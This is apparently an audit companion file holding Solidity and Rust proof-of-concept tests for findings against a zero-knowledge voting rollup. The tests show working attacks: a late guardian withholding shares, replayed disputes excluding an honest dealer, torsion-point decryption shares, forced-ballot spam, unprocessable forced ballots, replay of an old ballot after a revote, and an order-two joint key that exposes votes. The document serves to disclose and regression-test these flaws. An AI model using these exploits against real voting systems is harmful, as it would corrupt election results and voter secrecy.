# Proofs of concept for the open findings — 2026-12-23

**NOT FOR PROFIT** — civic public good, not a commercial product.

> **Update, later on 2026-12-23:** the findings are fixed on the review's branch, and v2 is rebuilt, so none
> of these tests passes there any more (most do not even compile: the functions they use are gone).
> What they show is now tested the other way round, in `smart-contracts/test/` and
> `voting_node/prover/tests/`. They run on the reviewed commit, `63ad5c9`.

Companion to [the whole-repository review](./2026-12-23-WholeRepo-Audit-ClaudeCode.md). These tests
**pass while the problem is there**. They are quoted here and not added to the test suites, because
the contracts and circuits are not changed by the review. When a finding is fixed, its test should
fail; turn its assertion round and keep it as a regression test.

Nothing here can be used against a real vote: neither rollup is deployed on a public network.

## v1 contracts: C-01, C-02, C-03, C-05, C-06

Save as `smart-contracts/test/GuardianPoC.t.sol` and run
`forge test --match-contract GuardianPoC -vv`. It uses the repository's own test helper.
Result on `63ad5c9` and on the branch of the review: 5 of 5 pass.

| Test | Finding |
|---|---|
| `test_TimeoutSkipsTheComplaintWindow_ResultHeldHostage` | C-01 |
| `test_ForceBallotSpamCost` | C-02 (prints the gas for one garbage ballot) |
| `test_AnyoneReplaysAnAnsweredDispute_HonestDealerExcluded` | C-03 |
| `test_NoFloorOnAnonymityOrCommittee` | C-05 |
| `test_LowOrderPointInDecryptionShare` | C-06 |

```solidity
// SPDX-License-Identifier: AGPL-3.0-or-later
pragma solidity 0.8.24;

import {IZkVotingRollup} from "../src/interfaces/IZkVotingRollup.sol";
import {BabyJub} from "../src/libraries/BabyJub.sol";
import {Guardians} from "../src/libraries/Guardians.sol";
import {Ops} from "../src/libraries/Ops.sol";
import {RollupTest} from "./helpers/RollupTest.sol";

contract GuardianPoC is RollupTest {
    /// One late guardian commits after KEYGEN_TIMEOUT and finalizes in the same block, so the
    /// recipients never get a complaint window. It never sent its shares, so two honest guardians
    /// of a 2-of-3 committee cannot open the result without the share it kept back.
    function test_TimeoutSkipsTheComplaintWindow_ResultHeldHostage() public {
        uint32 id = createElection();
        commitGuardian(id, 1);
        commitGuardian(id, 2);
        vm.warp(block.timestamp + Guardians.KEYGEN_TIMEOUT);
        commitGuardian(id, 3);          // attacker, last moment
        vm.recordLogs();
        rollup.finalizeKey(id);         // same block: COMPLAINT_WINDOW (1h) never ran
        assertEq(uint8(info(id).status), uint8(IZkVotingRollup.Status.Scheduled));

        // vote, close
        recordRequests();
        processQueue("");
        vm.warp(info(id).startTime);
        bytes memory ballots;
        for (uint256 v; v < 5; ++v) ballots = bytes.concat(ballots, castOnL2(id, v % 3, v));
        commit(ballots);
        settle();
        vm.warp(info(id).cutoffTime);
        vm.recordLogs();
        rollup.closeElection(id);
        recordRequests();
        processQueue("");
        assertEq(uint8(info(id).status), uint8(IZkVotingRollup.Status.Closed));

        // Guardians 1 and 2 (a full threshold) hold f1(j)+f2(j) but never received f3(j).
        for (uint8 j = 1; j <= 2; ++j) {
            uint256 have = addmod(dealtShare(1, j, 2), dealtShare(2, j, 2), ORDER);
            Guardians.Share[] memory sh = sharesFor(id, j, have);
            vm.expectRevert(Guardians.BadShares.selector);
            rollup.postDecryptionShares(id, j, sh);
        }
    }

    /// A signed dispute has no nonce and is not remembered once the dealer answers it, so any
    /// outsider replays the same calldata, waits one hour, and an honest dealer is excluded.
    function test_AnyoneReplaysAnAnsweredDispute_HonestDealerExcluded() public {
        uint32 id = createElection();
        commitAllGuardians(id);
        Guardians.Schnorr memory sig = sign(id, 1, keccak256(abi.encode("dispute", uint8(3))));
        rollup.openShareDispute(id, 3, 1, sig);
        rollup.revealShare(id, 3, dealtShare(3, 1, 2)); // dealer 3 answered honestly
        (,,, bool excluded,) = rollup.guardian(id, 3);
        assertFalse(excluded);

        address outsider = makeAddr("outsider");
        vm.startPrank(outsider);
        rollup.openShareDispute(id, 3, 1, sig);          // replay of public calldata
        vm.expectRevert(Guardians.DisputeOpen.selector); // and the key cannot be finalized meanwhile
        rollup.finalizeKey(id);
        vm.warp(block.timestamp + Guardians.REVEAL_WINDOW);
        rollup.expireShareDispute(id, 3);
        vm.stopPrank();
        (,,, excluded,) = rollup.guardian(id, 3);
        assertTrue(excluded, "honest dealer excluded by an outsider");
    }

    /// D = s*c1 + T with T of order 2 passes Chaum-Pedersen when the challenge is even, so a
    /// guardian can post a share that verifies and yet breaks every subset it is in.
    function test_LowOrderPointInDecryptionShare() public {
        vm.recordLogs();
        uint32 id = scheduledElection();
        recordRequests();
        processQueue("");
        vm.warp(info(id).startTime);
        bytes memory ballots;
        for (uint256 v; v < 4; ++v) ballots = bytes.concat(ballots, castOnL2(id, 0, v));
        commit(ballots);
        settle();
        vm.warp(info(id).cutoffTime);
        vm.recordLogs();
        rollup.closeElection(id);
        recordRequests();
        processQueue("");

        Guardians.Share[] memory bad = torsionShares(id, 2);
        rollup.postDecryptionShares(id, 2, bad);          // accepted
        postShares(id, 1);
        postShares(id, 3);
        uint256[] memory counts = new uint256[](3);
        counts[0] = 4;
        uint8[] memory s12 = new uint8[](2);
        (s12[0], s12[1]) = (2, 3);                         // lambda_2 = 3 is odd: torsion survives
        vm.expectRevert(IZkVotingRollup.DecryptionMismatch.selector);
        rollup.finalizeResult(id, counts, s12);
        (s12[0], s12[1]) = (1, 3);
        rollup.finalizeResult(id, counts, s12);           // but an honest subset still opens it
    }

    /// minBallots = 1 and a 1-of-1 committee are accepted: one official alone can open one ballot.
    function test_NoFloorOnAnonymityOrCommittee() public {
        IZkVotingRollup.ElectionConfig memory c = defaultConfig();
        c.minBallots = 1;
        c.threshold = 1;
        uint256[2][] memory one = new uint256[2][](1);
        one[0] = guardianKeys[0];
        c.guardians = one;
        uint32 id = createElection(c);
        assertEq(info(id).minBallots, 1);
        assertEq(info(id).guardianCount, 1);
    }

    /// Anyone, with no ballot and no roll entry, queues forced ballots the operator must process.
    function test_ForceBallotSpamCost() public {
        uint32 id = scheduledElection();
        vm.warp(info(id).startTime);
        vm.startPrank(makeAddr("spammer"));
        rollup.forceBallot(id, 1, 1, hex"01");
        uint256 g = gasleft();
        rollup.forceBallot(id, 2, 1, hex"01");
        emit log_named_uint("gas per garbage forced ballot (execution)", g - gasleft());
        vm.stopPrank();
    }

    // ---- helpers

    function sharesFor(uint32 id, uint8 j, uint256 s) internal view returns (Guardians.Share[] memory shares) {
        (uint256 pkX, uint256 pkY) = rollup.guardianPublicShare(id, j);
        uint256[4][] memory acc = rollup.accumulator(id);
        shares = new Guardians.Share[](acc.length);
        for (uint256 o; o < acc.length; ++o) {
            Guardians.Share memory sh;
            (sh.dX, sh.dY) = BabyJub.mul(acc[o][0], acc[o][1], s);
            uint256 w = uint256(keccak256(abi.encode("cp", j, o))) % ORDER;
            (sh.aX, sh.aY) = BabyJub.mulBase(w);
            (sh.bX, sh.bY) = BabyJub.mul(acc[o][0], acc[o][1], w);
            sh.z = addmod(w, mulmod(_e(id, o, j, pkX, pkY, acc[o], sh), s, ORDER), ORDER);
            shares[o] = sh;
        }
    }

    function torsionShares(uint32 id, uint8 j) internal view returns (Guardians.Share[] memory shares) {
        uint256 s = secretShare(id, j);
        (uint256 pkX, uint256 pkY) = rollup.guardianPublicShare(id, j);
        uint256[4][] memory acc = rollup.accumulator(id);
        shares = new Guardians.Share[](acc.length);
        for (uint256 o; o < acc.length; ++o) {
            for (uint256 t;; ++t) {
                Guardians.Share memory sh;
                (sh.dX, sh.dY) = BabyJub.mul(acc[o][0], acc[o][1], s);
                (sh.dX, sh.dY) = BabyJub.add(sh.dX, sh.dY, 0, BabyJub.P - 1); // + (0,-1), order 2
                uint256 w = uint256(keccak256(abi.encode("t", j, o, t))) % ORDER;
                (sh.aX, sh.aY) = BabyJub.mulBase(w);
                (sh.bX, sh.bY) = BabyJub.mul(acc[o][0], acc[o][1], w);
                uint256 e = _e(id, o, j, pkX, pkY, acc[o], sh);
                if (e % 2 != 0) continue;
                sh.z = addmod(w, mulmod(e, s, ORDER), ORDER);
                shares[o] = sh;
                break;
            }
        }
    }

    function _e(uint32 id, uint256 o, uint8 j, uint256 pkX, uint256 pkY, uint256[4] memory a, Guardians.Share memory sh)
        internal view returns (uint256)
    {
        return uint256(keccak256(abi.encode(
            Guardians.DECRYPT_DOMAIN, block.chainid, address(rollup), id, o, j,
            [pkX, pkY], [a[0], a[1]], [sh.dX, sh.dY], [sh.aX, sh.aY], [sh.bX, sh.bY]
        ))) % ORDER;
    }
}
```

## v2 circuits: R-01 to R-04

Save as `voting_node/prover/tests/audit_open.rs` and run
`cargo test --release --test audit_open -- --nocapture` in `voting_node/prover` (about 3 minutes on
4 cores). Result on the branch of the review: 4 of 4 pass.

| Test | Finding |
|---|---|
| `r01_a_forced_ballot_that_can_never_leave_the_queue` | R-01 |
| `r02_an_old_ballot_can_be_put_back_after_a_revote` | R-02 |
| `r03_a_voter_struck_off_before_the_start_is_still_counted` | R-03 |
| `r04_a_joint_key_of_order_two` | R-04 |

```rust
//! NOT FOR PROFIT - civic public good, not a commercial product.
//!
//! What the v2 circuits still allow (review of 2026-12-23, R-01 to R-04). These tests pass while
//! the problems are there; turn the assertions round when the circuits are fixed.
//! cargo test --release --test audit_open -- --nocapture

use std::panic::{catch_unwind, AssertUnwindSafe};
use std::sync::OnceLock;

use num::bigint::BigUint;
use plonky2::field::types::Field;
use zk_voting_prover::circuit::ChunkCircuit;
use zk_voting_prover::ecgfp5::{generator, order, Fq5, Point};
use zk_voting_prover::forced::ForcedBallotCircuit;
use zk_voting_prover::priority::PriorityCircuit;
use zk_voting_prover::state::*;
use zk_voting_prover::voter::*;

const TS: u64 = 1_000;
const CHAIN: u32 = 11_155_111;
const ROLLUP: [u8; 20] = [0xab; 20];
const KEY: u32 = 4242;

struct World {
    voter: VoterCircuit,
    chunk: ChunkCircuit,
    priority: PriorityCircuit,
    people: Vec<([F; 4], [F; 4])>,
    roll: Vec<Digest>,
}

fn felts(tag: u64) -> [F; 4] {
    std::array::from_fn(|i| F::from_canonical_u64(tag * 1_000 + i as u64 + 1))
}

fn world() -> &'static World {
    static W: OnceLock<World> = OnceLock::new();
    W.get_or_init(|| {
        let voter = VoterCircuit::build();
        let chunk = ChunkCircuit::build(1, &voter);
        let people: Vec<_> = (0..4).map(|k| (felts(k), felts(k + 100))).collect();
        let roll = people.iter().map(|(t, s)| identity_commitment(*t, *s)).collect();
        World { chunk, voter, priority: PriorityCircuit::build(1), people, roll }
    })
}

/// Large, unrelated numbers, as an honest voter's device draws them.
fn honest(seed: u32) -> Vec<BigUint> {
    (0..3).map(|i| BigUint::from(seed + 13).pow(90 + i) % order()).collect()
}

fn ballot(who: usize, choice: usize, randomness: Vec<BigUint>, key: Point) -> Option<SignedBallot> {
    let w = world();
    let tree = roll_tree(&w.roll);
    let secret = VoterSecret {
        trapdoor: w.people[who].0,
        secret: w.people[who].1,
        roll_index: who as u32,
        roll_siblings: tree.siblings(&roll_bits(who as u32)),
    };
    let statement = VoterStatement {
        domain: domain_of(CHAIN, &ROLLUP),
        election_id: 7,
        eligible_root: tree.root(),
        joint_key: key,
        question_sizes: vec![3],
        choices: vec![choice],
        randomness,
    };
    catch_unwind(AssertUnwindSafe(|| w.voter.prove(&secret, &statement))).ok().and_then(|r| r.ok())
}

fn key() -> Point {
    generator().mul(&BigUint::from(KEY))
}

fn state() -> State {
    let mut s = State::new();
    s.create_election(7, [1u8; 32], key(), &[3], &world().roll, 500, 2_000);
    s
}

fn chunk_proves(prev: Digest, w: &BallotWitness, ts: u64) -> bool {
    let c = &world().chunk;
    let proof = catch_unwind(AssertUnwindSafe(|| c.prove(domain_of(CHAIN, &ROLLUP), prev, OPS_START, ts, &[w.clone()])));
    proof.is_ok_and(|p| p.is_ok_and(|p| c.data.verify(p).is_ok()))
}

fn priority_proves(prev: Digest, w: &PriorityWitness) -> bool {
    let c = &world().priority;
    let proof = catch_unwind(AssertUnwindSafe(|| c.prove(domain_of(CHAIN, &ROLLUP), prev, OPS_START, TS, &[w.clone()])));
    proof.is_ok_and(|p| p.is_ok_and(|p| c.data.verify(p).is_ok()))
}

/// Which options hold a vote, opened with the election's secret key.
fn votes(s: &State) -> Vec<bool> {
    let sk = BigUint::from(KEY);
    s.accumulators[&7][..3].iter().map(|(a1, a2)| a2.sub(a1.mul(&sk)) != Point::Infinity).collect()
}

/// R-01. L1 queues this forced ballot, and the circuits can neither apply nor reject it.
#[test]
fn r01_a_forced_ballot_that_can_never_leave_the_queue() {
    let w = world();
    let mut randomness = honest(5);
    randomness[0] = BigUint::from(1u32); // c1 = G, and the empty sum is G
    let evil = ballot(0, 1, randomness, key()).expect("the voter circuit accepts it");
    let forced = ForcedBallotCircuit::build(&w.voter.data);
    let claim = forced.prove(&evil.proof, CHAIN, &ROLLUP).unwrap();
    forced.data.verify(claim).expect("L1 accepts it too");

    let s = state();
    let (prev, roll) = (s.root(), s.leaves[&7].eligible_root);
    let as_forced = SignedBallot { proof: w.chunk.dummy_voter_proof().clone(), ..evil.clone() };
    let mut apply = s.witness_for(&as_forced);
    apply.forced = true;
    apply.claim_root = roll;
    assert!(!chunk_proves(prev, &apply, TS), "cannot be applied");
    let mut reject = s.priority_witness(PriorityKind::ForcedReject, 7);
    reject.nullifier = evil.nullifier;
    reject.commitment = evil.commitment;
    reject.claim_root = roll;
    assert!(!priority_proves(prev, &reject), "cannot be rejected");

    // The same voter and choice with honest randomness goes through.
    let fair = ballot(0, 1, honest(5), key()).unwrap();
    let fair = SignedBallot { proof: w.chunk.dummy_voter_proof().clone(), ..fair };
    assert!(chunk_proves(prev, &s.clone().apply_forced(&fair, roll).unwrap(), TS));
}

/// R-02. A ballot carries no order, so the first one can replace the second.
#[test]
fn r02_an_old_ballot_can_be_put_back_after_a_revote() {
    let mut s = state();
    let first = ballot(0, 0, honest(5), key()).unwrap();
    let second = ballot(0, 2, honest(6), key()).unwrap();
    for (b, ts) in [(&first, TS), (&second, TS)] {
        let prev = s.root();
        assert!(chunk_proves(prev, &s.apply_ballot(b, ts).unwrap(), ts));
    }
    assert_eq!(votes(&s), [false, false, true], "the voter changed their vote");
    let prev = s.root();
    assert!(chunk_proves(prev, &s.apply_ballot(&first, TS + 1).unwrap(), TS + 1));
    assert_eq!(votes(&s), [true, false, false], "and somebody changed it back");
}

/// R-03. L1 has queued the strike before the start; a batch may still take the ballot first.
#[test]
fn r03_a_voter_struck_off_before_the_start_is_still_counted() {
    let mut s = state();
    let prev = s.root();
    let b = ballot(0, 0, honest(5), key()).unwrap();
    assert!(chunk_proves(prev, &s.apply_ballot(&b, TS).unwrap(), TS));
    let prev = s.root();
    assert!(priority_proves(prev, &s.disqualify(7, world().roll[0], 1).unwrap()));
    let prev = s.root();
    let close = s.close(7).unwrap();
    assert!(priority_proves(prev, &close));
    assert_eq!(close.leaf.ballot_count, 1);
}

/// R-04. The point of order 2 passes as a joint key. No ballot can then be applied, and a vote
/// can be read from the ballot without any key.
#[test]
fn r04_a_joint_key_of_order_two() {
    let bad = Point::Affine { x: Fq5::ZERO, y: Fq5::ZERO };
    let mut s = State::new();
    let root = s.root();
    assert!(priority_proves(root, &s.create(7, [1u8; 32], bad, &[3], 500, 2_000).unwrap()), "CREATE goes through");
    for k in &world().roll {
        s.register(7, *k).unwrap();
    }
    let odd = honest(5).into_iter().map(|r| if r.bit(0) { r } else { r - 1u32 }).collect();
    let b = ballot(0, 1, odd, bad).expect("the voter circuit accepts it");
    let read: Vec<bool> = b.ciphertexts.iter().map(|(_, c2)| *c2 == bad.add(generator())).collect();
    assert_eq!(read, [false, true, false], "the vote is readable by anyone");
    let mut apply = s.witness_for(&b);
    apply.forced = true;
    apply.claim_root = s.leaves[&7].eligible_root;
    assert!(!chunk_proves(s.root(), &apply, TS), "and the ballot cannot be applied");
}
```

On L1 the crafted ballot of R-01 was also sent through the real `FriForcedBallotVerifier`, with a
real proof of 159,528 bytes: it was queued (13.96M gas with calldata), three days passed, and any
account could call `activateDesertMode()`.
